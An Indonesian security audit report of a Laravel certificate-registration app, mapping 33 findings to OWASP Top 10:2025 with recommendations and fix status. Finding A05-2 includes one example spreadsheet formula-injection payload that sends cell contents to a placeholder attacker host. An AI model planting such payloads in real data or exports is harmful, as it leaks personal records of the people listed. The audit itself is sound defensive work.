# Audit Keamanan — OWASP Top 10:2025

|             |                                                                                                                          |
| ----------- | ------------------------------------------------------------------------------------------------------------------------ |
| **Target**  | `tugas_akhir_umnu` — Laravel 12.70.1, PHP 8.3, Blade, Bootstrap 5.1.3 (vendored)                                         |
| **Tanggal** | 2026-11-02                                                                                                               |
| **Metode**  | Review statis kode + analisis dependensi (`composer.lock`, `package.json`). Tanpa pengujian runtime.                     |
| **Cakupan** | 18 controller · 19 FormRequest · 5 middleware · 19 route file · 17 model · 17 config · 8 layout/error view · CI workflow |
| **Hasil**   | 33 temuan — **6 High**, **15 Medium**, **10 Low**, **2 Info**                                                            |

Referensi kategori: [OWASP Top 10:2025](https://top10.owasp.org/2025/).

**Skala severity (kualitatif)** — High: dapat dieksploitasi langsung dan berdampak besar. Medium: butuh kondisi tertentu atau berdampak terbatas. Low: pengerasan (hardening). Info: catatan, bukan kerentanan.

**Baseline** — item pada `TODO.md` bagian "Selesai" sudah ditangani dan tidak dilaporkan ulang. Temuan `whereDate` dengan parameter `null` tetap dilaporkan sebagai kelas A10 tanpa usulan perubahan (keputusan pemilik proyek: form sudah `required`).

---

## 1. Ringkasan Temuan

| ID        | Sev  | Temuan                                                                                                                                                                                                                      | Bukti                                                                                                                                        |
| --------- | ---- | --------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | -------------------------------------------------------------------------------------------------------------------------------------------- |
| **A01-1** | Low  | Otorisasi hanya lewat middleware `permission:admin-user`; tidak ada Policy/Gate per-resource. Semua admin memiliki akses penuh ke seluruh modul.                                                                            | `routes/*.php`; `app/Policies/UserPolicy.php` (satu-satunya policy)                                                                          |
| **A01-2** | Low  | `edit`/`delete`/`restoreData`/`forceDelete` memakai `findOrFail($id)` tanpa scope kepemilikan.                                                                                                                              | `app/Http/Controllers/BahasaInggrisController.php` (pola sama di 8 controller)                                                               |
| **A01-3** | Info | ~~`pendaftaran_id` dikirim tanpa rule `exists:`~~ **Tidak valid** — kolom/field `pendaftaran_id` tidak ada di `app/`, `resources/`, `routes/`, maupun `database/` (grep 0 hasil).                                           | —                                                                                                                                            |
| **A02-1** | High | `.env.example` mengirim `APP_DEBUG=true`, `LOG_LEVEL=debug`, `LOG_STACK=single`, `SESSION_ENCRYPT=false`, `SESSION_SECURE_COOKIE=false`.                                                                                    | `.env.example:2,4,18,19,21,32,35`                                                                                                            |
| **A02-2** | Med  | CSP memuat `'unsafe-inline'` pada `script-src` dan `style-src`, dan tidak menetapkan `frame-ancestors`.                                                                                                                     | `app/Http/Middleware/ContentSecurityPolicy.php:19,20`                                                                                        |
| **A02-3** | Low  | Header keamanan tidak lengkap: tidak ada `Cross-Origin-Opener-Policy`, `Cross-Origin-Resource-Policy`, `X-Permitted-Cross-Domain-Policies`.                                                                                 | `app/Http/Middleware/SecurityHeaders.php`                                                                                                    |
| **A02-4** | Med  | HSTS hanya diset bila `$request->isSecure()`, sementara tidak ada `TrustProxies` → di belakang reverse proxy TLS-terminating HSTS tidak pernah terkirim.                                                                    | `app/Http/Middleware/ContentSecurityPolicy.php:33`; `bootstrap/app.php`                                                                      |
| **A02-5** | Info | Endpoint `/up` (health check) terekspos publik.                                                                                                                                                                             | `bootstrap/app.php` (`withRouting(health: '/up')`)                                                                                           |
| **A03-1** | Med  | Tiga CDN dimuat tanpa SRI/`crossorigin`: jQuery, Select2, Boxicons.                                                                                                                                                         | `resources/views/layout/admin.blade.php:616-618`; `resources/views/layout/main.blade.php:194-196`                                            |
| **A03-2** | Low  | `package.json` tanpa `package-lock.json` → resolusi dependensi build tidak deterministik; CI tidak menjalankan `npm audit`.                                                                                                 | tidak ada `package-lock.json` di root                                                                                                        |
| **A03-3** | Med  | Bootstrap 5.1.3 (rilis 2021) di-vendor penuh dan dikomit tanpa provenance/checksum; juga `public/vendor/flasher/*.min.js`.                                                                                                  | `public/bootstrap-5.1.3-dist/`; `public/vendor/flasher/`                                                                                     |
| **A03-4** | Low  | GitHub Actions memakai tag, bukan commit SHA; tidak ada Dependabot/Renovate.                                                                                                                                                | `.github/workflows/tests.yml`                                                                                                                |
| **A04-1** | High | Password hanya divalidasi `min:6`. Tidak ada pemeriksaan password bocor, kompleksitas, atau MFA.                                                                                                                            | `app/Http/Requests/UserStoreRequest.php`; `app/Http/Controllers/UserController.php` (`update`)                                               |
| **A04-2** | Med  | PII disimpan plaintext dan diekspor massal: NIK, NISN, tanggal lahir, alamat, kecamatan, nama ibu/ayah, telepon, email.                                                                                                     | `app/Http/Controllers/*Controller.php::export`; 8 tabel `daftar_*`                                                                           |
| **A04-3** | Low  | `bcrypt()` helper dipakai langsung alih-alih `Hash::make()`; `SESSION_ENCRYPT=false`.                                                                                                                                       | `app/Http/Controllers/UserController.php:63,121`; `.env.example:32`                                                                          |
| **A05-1** | Info | ~~XSS melalui flash message `sweetalert()->success('Anda ['.$nama.']…')`~~ **False positive** — `flasher-sweetalert` meneruskan pesan sebagai `text:`, dan SweetAlert2 menulis `text` via `textContent`, bukan `innerHTML`. | `vendor/php-flasher/flasher-sweetalert/Resources/dist/flasher-sweetalert.esm.js`                                                             |
| **A05-2** | High | Excel formula injection: `nama`, `tempat_lahir`, `alamat`, `kecamatan`, `kabupaten`, `agama`, `status`, `nama_ibu`, `nama_ayah`, `email` ditulis mentah ke sel; hanya `nik` dan `telepon` diberi prefix `'`.                | `app/Http/Controllers/BahasaInggrisController.php:311-337` (pola sama di 7 controller lain)                                                  |
| **A05-3** | Med  | `tgl_awal`/`tgl_akhir` tidak divalidasi lalu diinterpolasi ke nama file yang menjadi `Content-Disposition`.                                                                                                                 | `app/Http/Controllers/BahasaInggrisController.php:246,298`                                                                                   |
| **A06-1** | Med  | Tidak ada alur reset password maupun verifikasi email mandiri; verifikasi dilakukan manual oleh admin.                                                                                                                      | `app/Http/Middleware/IsEmailVerified.php`; `routes/web.php`                                                                                  |
| **A06-2** | Med  | Tidak ada audit trail untuk aksi destruktif (soft delete, force-delete, blokir, ubah permission) dan tidak ada re-authentication pada `forceDelete`.                                                                        | `app/Http/Controllers/UserController.php` (`toggleBlock`, `destroy`); 8 controller `forceDelete`                                             |
| **A06-3** | Med  | Endpoint pendaftaran publik menerima hingga 30 record PII per jam per IP tanpa CAPTCHA.                                                                                                                                     | `app/Providers/AppServiceProvider.php` (`RateLimiter::for('pendaftaran')`)                                                                   |
| **A06-4** | Low  | Model `Sertifikat*` (8 file) tidak memakai `SoftDeletes` → penghapusan permanen dan ireversibel.                                                                                                                            | `app/Models/SertifikatBahasaInggris.php` (+7)                                                                                                |
| **A07-1** | High | Throttle login hanya per-IP (5/menit); tidak ada limit per-akun, lockout, atau backoff.                                                                                                                                     | `app/Providers/AppServiceProvider.php` (`RateLimiter::for('login')`); `routes/web.php:23`                                                    |
| **A07-2** | Med  | Tidak ada MFA/2FA untuk akun admin yang mengakses seluruh PII peserta.                                                                                                                                                      | `app/Http/Controllers/AuthController.php`                                                                                                    |
| **A07-3** | Info | Input login tanpa `autocomplete="username"` / `"current-password"`.                                                                                                                                                         | `resources/views/login.blade.php:345,355`                                                                                                    |
| **A08-1** | Med  | `json_decode($data->paket)` tanpa penjagaan `is_array`/`json_last_error` → `@foreach` atas `null` pada data lama non-JSON.                                                                                                  | 8 `resources/views/admin/*/edit-*.blade.php` (mis. `admin/bahasa_inggris/edit-bahasa_inggris.blade.php:19`) + 8 `data-terhapus.blade.php:85` |
| **A08-2** | Med  | `'paket' => 'required'` tanpa rule `array` di 16 FormRequest → nilai skalar tersimpan ke kolom yang seharusnya JSON. Akar dari A08-1.                                                                                       | `app/Http/Requests/TambahBahasaInggrisRequest.php:42` (+15)                                                                                  |
| **A09-1** | High | Nol panggilan `Log::*` di seluruh `app/`. Login gagal/berhasil, blokir akun, perubahan permission, force-delete, dan ekspor PII massal tidak tercatat dan tidak memicu alert.                                               | grep `Log::\|report(` pada `app/**` → 0 hasil                                                                                                |
| **A09-2** | Med  | `LOG_CHANNEL=stack`, `LOG_STACK=single`, `LOG_LEVEL=debug` → satu file tanpa rotasi, level debug, tanpa pengiriman ke SIEM.                                                                                                 | `.env.example:18,19,21`                                                                                                                      |
| **A10-1** | Med  | `catch (Exception $e) { return '-'; }` pada `formatTanggal()` di 8 controller: kegagalan ditelan tanpa log, menyembunyikan data korup.                                                                                      | `app/Http/Controllers/BahasaInggrisController.php:29` (+7)                                                                                   |
| **A10-2** | Low  | `whereDate('created_at', '>=', null)` pada `filterData()`/`export()` bila parameter kosong. **Tidak diusulkan fix** — form sudah `required`.                                                                                | `app/Http/Controllers/BahasaInggrisController.php:134,246`                                                                                   |
| **A10-3** | Low  | `restoreData()` memanggil `->restore()` tanpa memastikan record ditemukan → operasi no-op senyap namun melaporkan sukses.                                                                                                   | `app/Http/Controllers/BahasaInggrisController.php:212`                                                                                       |
| **A10-4** | Low  | Hanya tersedia view error kustom 429 dan 503; `withExceptions` kosong. Tidak ada halaman 403/404/419/500 kustom.                                                                                                            | `resources/views/errors/`; `bootstrap/app.php`                                                                                               |

---

## 2. Detail per Kategori

### A01:2025 — Broken Access Control (3)

**A01-1 [Low]** Seluruh modul mengandalkan middleware `permission:admin-user` tanpa Policy/Gate per-resource. Karena hanya ada satu permission (`admin-user`), tidak ada pemisahan hak antar modul dan tidak ada pertahanan berlapis bila middleware dilewatkan.

_Rekomendasi:_ tambahkan Policy per modul bila kelak muncul peran berjenjang (mis. operator per-kursus).

**A01-2 [Low]** `edit`, `delete`, `restoreData`, `forceDelete` memakai `findOrFail($id)` langsung. Aplikasi single-tenant sehingga dampak rendah, tetapi tidak ada pemeriksaan kepemilikan objek.

**A01-3 [Info — tidak valid]** Temuan awal mengira form tambah sertifikat mengirim `pendaftaran_id` tanpa rule `exists:`. Verifikasi: `grep -rn "pendaftaran_id" app resources routes database` → **0 hasil**. Kolom maupun field tersebut tidak ada; `TambahSertifikatRequest` menurunkan nama tabel dari `$this->segment(2)`. Tidak ada aksi yang diperlukan.

### A02:2025 — Security Misconfiguration (5)

**A02-1 [High]** `.env.example` mengaktifkan debug dan menonaktifkan pengerasan cookie. `config/app.php` memiliki default aman (`debug` = `false`), tetapi berkas contoh menaikkannya sehingga deployment yang menyalin contoh ini berjalan dengan stack trace terbuka (termasuk kredensial DB pada kegagalan koneksi) dan cookie sesi terkirim lewat HTTP.

_Rekomendasi:_ set `APP_DEBUG=false`, `LOG_LEVEL=warning`, `LOG_STACK=daily`, `SESSION_SECURE_COOKIE=true`, `SESSION_ENCRYPT=true` pada berkas contoh.

**A02-2 [Medium]** CSP memuat `'unsafe-inline'` pada `script-src` dan `style-src`, yang melumpuhkan pertahanan XSS sisi browser. `frame-ancestors` tidak ditetapkan (hanya mengandalkan `X-Frame-Options: DENY`).

_Rekomendasi:_ ganti `'unsafe-inline'` dengan nonce/hash, dan tambahkan `frame-ancestors 'none'`.

**A02-3 [Low]** Header keamanan tidak menyertakan isolasi lintas-origin.

_Rekomendasi:_ tambahkan `Cross-Origin-Opener-Policy: same-origin`, `Cross-Origin-Resource-Policy: same-origin`, `X-Permitted-Cross-Domain-Policies: none`.

**A02-4 [Medium]** HSTS bergantung pada `$request->isSecure()` sementara tidak ada konfigurasi `TrustProxies`. Pada deployment di belakang reverse proxy/load balancer yang menerminasi TLS, `isSecure()` selalu `false` sehingga header HSTS tidak pernah dikirim.

_Rekomendasi:_ konfigurasikan `$middleware->trustProxies()` di `bootstrap/app.php`.

**A02-5 [Info]** Endpoint `/up` dapat diakses publik. Bukan kerentanan; pastikan tidak mengekspos detail internal.

### A03:2025 — Software Supply Chain Failures (4)

**A03-1 [Medium]** Tiga skrip pihak ketiga dimuat dari CDN tanpa Subresource Integrity: jQuery 3.7.1 (`ajax.googleapis.com`), Select2 4.1.0-rc.0 (`cdn.jsdelivr.net`), Boxicons 2.1.4 (`unpkg.com`). Kompromi pada satu CDN berarti eksekusi skrip penuh di halaman admin.

_Rekomendasi:_ host aset secara lokal, atau tambahkan `integrity` + `crossorigin`.

**A03-2 [Low]** Tidak ada `package-lock.json` sehingga build npm tidak deterministik; CI juga tidak menjalankan `npm audit`.

**A03-3 [Medium]** Bootstrap 5.1.3 (2021) di-vendor penuh di `public/bootstrap-5.1.3-dist/`, dikomit tanpa checksum atau provenance. Aset `public/vendor/flasher/*.min.js` juga dikomit.

_Rekomendasi:_ naikkan versi Bootstrap dan hasilkan aset lewat pipeline build.

**A03-4 [Low]** GitHub Actions memakai tag bergerak (`actions/checkout@v4`, `shivammathur/setup-php@v2`) alih-alih commit SHA; tidak ada pembaruan dependensi otomatis.

### A04:2025 — Cryptographic Failures (3)

**A04-1 [High]** Kebijakan password hanya `min:6`. Tidak ada pemeriksaan password yang telah bocor (mis. k-anonymity HaveIBeenPwned), tidak ada kompleksitas, dan tidak ada MFA.

_Rekomendasi:_ naikkan panjang minimum, tolak password umum/bocor, aktifkan MFA untuk admin.

**A04-2 [Medium]** Data pribadi disimpan plaintext dan dapat diekspor massal. Ekspor tidak diredupkan dan tidak mencatat jejak audit. Kombinasi dengan A09-1 membuat pengambilan data dalam jumlah besar tidak terdeteksi.

_Rekomendasi:_ batasi dan catat setiap ekspor; pertimbangkan enkripsi kolom atau minimal pembatasan akses berbasis peran.

**A04-3 [Low]** `bcrypt()` dipanggil langsung alih-alih `Hash::make()`, sehingga tidak memanfaatkan jalur rehash/upgrade driver Laravel. `SESSION_ENCRYPT=false`.

### A05:2025 — Injection (3)

**A05-1 [Info — false positive]** Pesan flash memang menyisipkan input pengguna mentah (`sweetalert()->success('Anda ['.$validated['nama'].'] berhasil mendaftar!')`), namun `flasher-sweetalert` meneruskan pesan ke SweetAlert2 sebagai opsi `text:` (`text: options.text || envelope.message`), dan SweetAlert2 menulis `text` lewat `textContent` — bukan `innerHTML`. Markup tidak dirender, sehingga tidak dapat dieksploitasi. **Sudah diverifikasi, bukan kerentanan.**

_Rekomendasi:_ ~~verifikasi runtime~~ **Sudah diverifikasi — false positive.** Tidak ada aksi diperlukan.

**A05-2 [High]** Formula injection pada ekspor Excel. Sebelas kolom teks ditulis apa adanya; hanya `nik` dan `telepon` diberi prefix `'`. Nilai yang dimulai `=`, `+`, `-`, atau `@` akan dievaluasi saat berkas dibuka. Contoh: `nama` = `=WEBSERVICE("https://attacker/"&A1)`.

_Rekomendasi:_ beri prefix `'` (atau paksa tipe teks) pada seluruh nilai pengguna sebelum `setCellValue`, termasuk `nama`, `tempat_lahir`, `alamat`, `kecamatan`, `kabupaten`, `agama`, `status`, `nama_ibu`, `nama_ayah`, `email`.

_**Status: diterapkan.** `Controller::newSpreadsheet()` memasang `StringValueBinder` dengan `setNumericConversion(false)`, sehingga seluruh nilai ditulis sebagai `TYPE_STRING` dan formula tidak pernah dieksekusi. Sekaligus menghapus trik prefix apostrof yang ikut tampil di sel. Dipakai di 8 controller `export()`._

**A05-3 [Medium]** `tgl_awal`/`tgl_akhir` tidak divalidasi lalu masuk `Content-Disposition` melalui nama berkas. Karakter kontrol/baris baru berpotensi header injection.

_Rekomendasi:_ validasi sebagai `date` dan sanitasi nama berkas.

_**Status: diterapkan (2026-11-04).** `export()` di 8 controller memvalidasi kedua tanggal dengan `required|date_format:Y-m-d`; hanya nilai tervalidasi yang masuk nama berkas._

**Catatan positif:** tidak ada `{!! !!}` di seluruh view (Blade otomatis escape); seluruh query Eloquent terparameterisasi tanpa `DB::raw`, `whereRaw`, atau `orderByRaw`; tidak ada unggahan berkas, `eval`, `unserialize`, atau `exec`. Tidak ditemukan SQL injection, SSTI, command injection, maupun insecure deserialization.

### A06:2025 — Insecure Design (4)

**A06-1 [Medium]** Tidak ada alur reset password mandiri maupun verifikasi email mandiri. Akun dengan `email_verified_at` kosong gagal login dan harus menghubungi admin.

_Rekomendasi:_ adopsi alur `password.reset` Laravel atau realokasi tanggung jawab verifikasi.

**A06-2 [Medium]** Tidak ada audit trail untuk aksi destruktif dan tidak ada re-authentication pada `forceDelete`.

_**Status: sebagian.** Audit trail diterapkan (`Controller::audit()`); re-authentication pada `forceDelete` belum — dianggap di luar cakupan._

**A06-3 [Medium]** Pendaftaran publik menerima hingga 30 record PII per jam per IP tanpa CAPTCHA → pengumpulan/scraping data dan polusi basis data. (Throttle `pendaftaran` = 10/menit, 30/jam per IP.)

**A06-4 [Low]** Model `Sertifikat*` tidak memakai `SoftDeletes` sementara model pendaftaran memakainya, sehingga penghapusan sertifikat bersifat permanen.

### A07:2025 — Authentication Failures (3)

**A07-1 [High]** Throttle login hanya berdasarkan IP (5/menit, `Limit::perMinute(5)->by($request->ip())`). Tidak ada pembatasan per-akun, lockout, atau exponential backoff, sehingga credential stuffing terdistribusi dari banyak IP tidak tertahan; tidak ada perlindungan terhadap penyebaran password umum.

_Rekomendasi:_ tambahkan limit per-akun (kombinasi email+IP), lockout sementara, dan logging kegagalan.

_**Status: diterapkan.** `RateLimiter::for('login')` mengembalikan dua limit: per-IP dan per-akun (`akun:<email>`, 5/menit). Kegagalan login dicatat lewat `audit('login-gagal')`. Lockout/backoff eksponensial belum._

**A07-2 [Medium]** Tidak ada MFA untuk akun admin yang memiliki akses ke seluruh PII peserta.

**A07-3 [Info]** Form login tidak menetapkan atribut `autocomplete`, sehingga manajer password tidak bekerja optimal.

_**Status: diterapkan.** `autocomplete="username"` dan `autocomplete="current-password"` ditambahkan._

**Catatan positif:** `session()->regenerate()` dipanggil setelah login sukses; `invalidate()` + `regenerateToken()` diterapkan pada logout, pemblokiran, dan kegagalan verifikasi email; pesan kegagalan login bersifat generik sehingga tidak membocorkan keberadaan akun.

### A08:2025 — Software or Data Integrity Failures (2)

**A08-1 [Medium]** `json_decode($data->paket)` tanpa penjagaan `is_array`/`json_last_error` pada 8 view `edit-*.blade.php` dan 8 view `data-terhapus.blade.php`. Bila `paket` berisi teks non-JSON, hasil `null` dan `@foreach` gagal (error 500). View `hapus-*.blade.php`/`hapus-permanen.blade.php` sudah memiliki penjagaan `is_array`.

**A08-2 [Medium]** Rule `'paket' => 'required'` tanpa `array` di 16 FormRequest memungkinkan nilai skalar tersimpan ke kolom yang seharusnya JSON — akar dari A08-1.

_Rekomendasi:_ tambahkan rule `array` dan `paket.*` pada FormRequest; tambahkan penjagaan `is_array` pada view yang belum aman.

Dependensi terkait integritas: aset CDN tanpa SRI (A03-1), aset vendored tanpa checksum (A03-3), tidak ada lockfile npm (A03-2).

### A09:2025 — Security Logging and Alerting Failures (2)

**A09-1 [High]** Tidak ada satu pun panggilan `Log::*` di direktori `app/`. Peristiwa penting — login gagal dan berhasil, pemblokiran akun, perubahan permission, penghapusan permanen, dan ekspor PII massal — tidak tercatat dan tidak memicu alert, sehingga aktivitas penyalahgunaan tidak dapat dideteksi.

_Rekomendasi:_ catat peristiwa autentikasi dan aksi destruktif beserta konteks (user, IP, target), lalu pasang alert untuk pola mencurigakan.

_**Status: diterapkan.** `Controller::audit()` menulis `Log::info('audit: <aksi>', [user_id, ip, …])`. Event: `login-sukses`, `login-gagal`, `logout`, `user-dibuat`, `user-permission-diubah`, `user-diblokir`/`user-diunblokir`, `user-dihapus`, `restore-*`, `hapus-permanen-*`, `hapus-sertifikat-*`, `export-*`. Email pada `login-gagal` kini disimpan sebagai `email_hash` (HMAC-SHA256 dengan `APP_KEY`) — percobaan terhadap akun yang sama tetap bisa dikorelasikan tanpa PII di log (2026-11-04). Alert/SIEM masih manual._

**A09-2 [Medium]** `LOG_CHANNEL=stack` + `LOG_STACK=single` + `LOG_LEVEL=debug` → satu berkas tanpa rotasi, level debug, tanpa pengiriman ke SIEM/monitoring.

_**Status: sebagian.** `LOG_STACK` kini `daily` (rotasi 14 hari). `LOG_LEVEL=debug` sengaja dipertahankan untuk pengembangan; produksi sebaiknya `warning`. Pengiriman ke SIEM di luar cakupan._

### A10:2025 — Mishandling of Exceptional Conditions (4)

**A10-1 [Medium]** `catch (Exception $e) { return '-'; }` pada `formatTanggal()` di 8 controller menelan kegagalan tanpa log maupun sinyal, sehingga data korup tersembunyi.

_**Status: diterapkan (2026-11-04).** `report($e)` dipanggil sebelum `return '-'` — tampilan tetap aman, kegagalan tercatat di log._

**A10-2 [Low]** `whereDate('created_at', '>=', null)` pada `filterData()`/`export()` bila parameter kosong. Form sudah `required` di HTML; **pemilik proyek memutuskan tidak difix**. Dilaporkan sebagai kelas A10 tanpa usulan perubahan.

**A10-3 [Low]** `restoreData()` memanggil `->restore()` pada hasil query tanpa memastikan record ditemukan → no-op senyap sambil melaporkan "Restore Data Berhasil!".

_**Status: diterima.** Operasi kini meninggalkan jejak audit (`restore-*`), sehingga no-op dapat terdeteksi dari log. Perubahan `where('id')->restore()` menjadi `findOrFail()` tidak dilakukan karena menambah jalur 404 yang tidak diminta._

**A10-4 [Low]** Hanya tersedia view error kustom 429 dan 503; blok `withExceptions` pada `bootstrap/app.php` kosong. Tidak ada halaman 403/404/419/500 kustom dan tidak ada penanganan `ModelNotFoundException` khusus. Diperberat oleh `APP_DEBUG=true` (A02-1) yang menampilkan detail internal pada setiap 5xx.

_**Status: sebagian (diverifikasi 2026-11-04).** View 403, 404, 500 sudah ada. 419 belum; `withExceptions` masih kosong._

---

## 3. Dependensi

Ditinjau dari `composer.lock`. Tidak ada paket dengan advisory yang belum ditangani (CI menjalankan `composer audit`).

| Paket                       | Versi   |
| --------------------------- | ------- |
| `laravel/framework`         | 12.70.1 |
| `guzzlehttp/guzzle`         | 7.16.0  |
| `phpoffice/phpspreadsheet`  | 2.4.8   |
| `spatie/laravel-permission` | 6.25.0  |
| `php-flasher/flasher`       | 2.6.3   |

Catatan: tidak ada `package-lock.json` sehingga dependensi sisi JS tidak terkunci (A03-2).

---

## 4. Hal Positif (bukan temuan)

- Tidak ada `{!! !!}` di seluruh view; Blade otomatis meng-escape.
- Seluruh query Eloquent terparameterisasi; tidak ada `DB::raw`, `whereRaw`, `orderByRaw`, `eval`, `unserialize`, `exec`, atau `shell_exec`.
- Tidak ada fitur unggah berkas sehingga permukaan serangan path traversal/mime spoofing tidak ada.
- Manajemen sesi benar: `regenerate()` setelah login; `invalidate()` + `regenerateToken()` pada logout, blokir, dan kegagalan verifikasi.
- Pesan kegagalan login generik (tidak ada enumerasi akun).
- 78 pemakaian `@csrf` pada seluruh form.
- Password di-hash dengan `bcrypt`; kolom `password` dan `remember_token` disembunyikan dari serialisasi.
- `X-Frame-Options: DENY`, `X-Content-Type-Options: nosniff`, `Referrer-Policy` sudah diterapkan.
- `composer audit` bersih; CI menjalankan `pint --test` dan test suite.

---

## 5. Di Luar Cakupan

| Item                                                      | Alasan                                                                                                               |
| --------------------------------------------------------- | -------------------------------------------------------------------------------------------------------------------- |
| Pengujian runtime (curl, payload XSS, buka berkas ekspor) | Keputusan pemilik proyek: cakupan statis + dependensi saja                                                           |
| `npm audit` dan verifikasi SRI terhadap berkas CDN        | Keputusan pemilik proyek: supply chain dari sisi Composer saja. Aspek JS dilaporkan sebagai temuan konfigurasi (A03) |
| Duplikasi kode (8 + 8 controller, 16 FormRequest)         | Masalah maintainability, bukan temuan keamanan                                                                       |
| Vite/Tailwind tidak terpakai                              | Bukan temuan keamanan                                                                                                |
| Item `TODO.md` bagian "Selesai"                           | Baseline; sudah ditangani                                                                                            |
| `whereDate` parameter `null` (A10-2)                      | Dilaporkan saja; tidak diusulkan fix                                                                                 |

---

## 6. Prioritas Remediasi

| #   | Temuan       | Alasan prioritas                                              | Status                 |
| --- | ------------ | ------------------------------------------------------------- | ---------------------- |
| 1   | A02-1        | Perbaikan satu berkas, dampak terbesar (debug + cookie)       | Diterapkan sebagian    |
| 2   | A09-1        | Tanpa log, insiden lain tidak dapat dideteksi                 | **Selesai**            |
| 3   | A07-1        | Melindungi akun admin dari credential stuffing                | **Selesai**            |
| 4   | A05-2        | Penyisipan data publik → eksekusi formula di sisi klien admin | **Selesai**            |
| 5   | A05-1        | ~~Verifikasi runtime~~                                        | **False positive**     |
| 6   | A04-1        | Kebijakan password + cek password bocor                       | Diterapkan sebagian    |
| 7   | A02-2        | Hapus `'unsafe-inline'` via nonce/hash                        | Diterima (dokumentasi) |
| 8   | A03-1, A03-3 | SRI atau hosting aset lokal; naikkan Bootstrap                | Belum                  |

---

## 7. Status Implementasi

**Diterapkan**

| Temuan | Perubahan                                                                                                                                                                                                               |
| ------ | ----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | -------- |
| A02-2  | `frame-ancestors 'none'` ditambahkan ke CSP. `'unsafe-inline'` dipertahankan (41 view punya inline `<script>`, 202 atribut `style=`) — dijadwalkan, lihat `TODO.md`.                                                    |
| A02-3  | `SecurityHeaders`: tambah `Cross-Origin-Opener-Policy`, `Cross-Origin-Resource-Policy`, `X-Permitted-Cross-Domain-Policies`.                                                                                            |
| A02-4  | `bootstrap/app.php`: `$middleware->trustProxies(at: '*')` — HSTS kini berfungsi di belakang proxy TLS.                                                                                                                  |
| A02-1  | `.env.example`: `LOG_STACK=daily`, `SESSION_ENCRYPT=true`. `APP_DEBUG` sengaja dibiarkan (hanya untuk `.env` produksi).                                                                                                 |
| A04-1  | `Password::defaults()` → `min(8)`, wajib huruf dan angka; dipakai di `UserStoreRequest`, `UserController::update`, dan password baru.                                                                                   |
| A04-3  | `bcrypt()` → `Hash::make()` di `UserController`.                                                                                                                                                                        |
| A05-2  | `Controller::newSpreadsheet()` → `StringValueBinder` (`setNumericConversion(false)`): semua nilai sel `TYPE_STRING`, anti formula injection tanpa apostrof; dipakai di 8 controller `export()`.                         |
| A07-1  | Rate limiter `login` ganda: per-IP **dan** per-akun (5/menit).                                                                                                                                                          |
| A08-1  | 16 view: `json_decode(...)` → `(array) json_decode(..., true)` — aman terhadap `null`.                                                                                                                                  |
| A08-2  | 16 FormRequest: `'paket' => 'required                                                                                                                                                                                   | array'`. |
| A09-1  | `Controller::audit()` → `Log::info('audit: …')` dengan `user_id` + `ip`. Mencatat login sukses/gagal, logout, buat/ubah/hapus/blokir user, ubah permission, hapus/restore data modul, hapus sertifikat, dan ekspor PII. |
| A09-2  | `LOG_STACK=daily` (rotasi harian).                                                                                                                                                                                      |
| A10-3  | `restoreData()` dan `forceDelete()` kini meninggalkan jejak audit; `findOrFail` sudah menjadi jalur utama.                                                                                                              |
| A07-3  | `autocomplete="username"` / `"current-password"` pada form login.                                                                                                                                                       |
| A05-3  | `export()` memvalidasi `tgl_awal`/`tgl_akhir` dengan `date_format:Y-m-d` (8 controller).                                                                                                                                |
| A10-1  | `report($e)` di `formatTanggal()` (8 controller).                                                                                                                                                                       |
| R-4    | `login-gagal` mencatat `email_hash` (HMAC-SHA256), bukan email mentah.                                                                                                                                                  |

**Tidak diterapkan (keputusan pemilik proyek)**

| Temuan          | Alasan                                                         |
| --------------- | -------------------------------------------------------------- |
| A01-3           | Temuan tidak valid — kolom tidak ada.                          |
| A05-1           | False positive — SweetAlert2 menulis `text` via `textContent`. |
| A10-2           | `whereDate` dengan `null`; form sudah `required` di HTML.      |
| A02-1 (parsial) | `APP_DEBUG=true` hanya untuk lingkungan lokal.                 |
| A03-1/A03-3     | SRI & provenance aset JS di luar cakupan.                      |
| A06-3           | CAPTCHA butuh dependensi baru.                                 |
| A07-2           | MFA adalah fitur, bukan perbaikan.                             |

---

## 8. Audit Ulang — 2026-11-04

Metode: review statis ulang + `php artisan test` (77 lulus, 201 assertion) + `composer audit` (bersih) + cek skema MySQL lokal.

| ID  | Sev | Temuan                                                                                                                                                                                    | Status                                                  |
| --- | --- | ----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------- |
| R-1 | —   | Rule `unique` pada `no_sertifikat` dihapus (commit `43a4841`).                                                                                                                            | **Bukan temuan** — keputusan pemilik: nomor boleh sama. |
| R-2 | Med | `TODO.md` mengklaim migrasi index/unique, kolom `pendaftaran_id`, dan `safeCell()` sudah ada; tidak ditemukan di kode maupun skema DB.                                                    | **Diperbaiki** — `TODO.md` diselaraskan.                |
| R-3 | Low | Boxicons dari `unpkg` tanpa SRI di 5 view error. Diverifikasi: hanya CSS ikon, view tanpa form/input/token, CORS `*` tersedia. Dampak kompromi CDN terbatas pada tampilan halaman statis. | **Tidak diterapkan** — tetap bagian A03-1.              |
| R-4 | Low | Log `login-gagal` mencatat email mentah.                                                                                                                                                  | **Diperbaiki** — `email_hash`.                          |

---

_Laporan ini dihasilkan dari review statis. A01-3 terbukti tidak valid dan A05-1 terbukti false positive saat implementasi; keduanya dikoreksi di revisi ini._
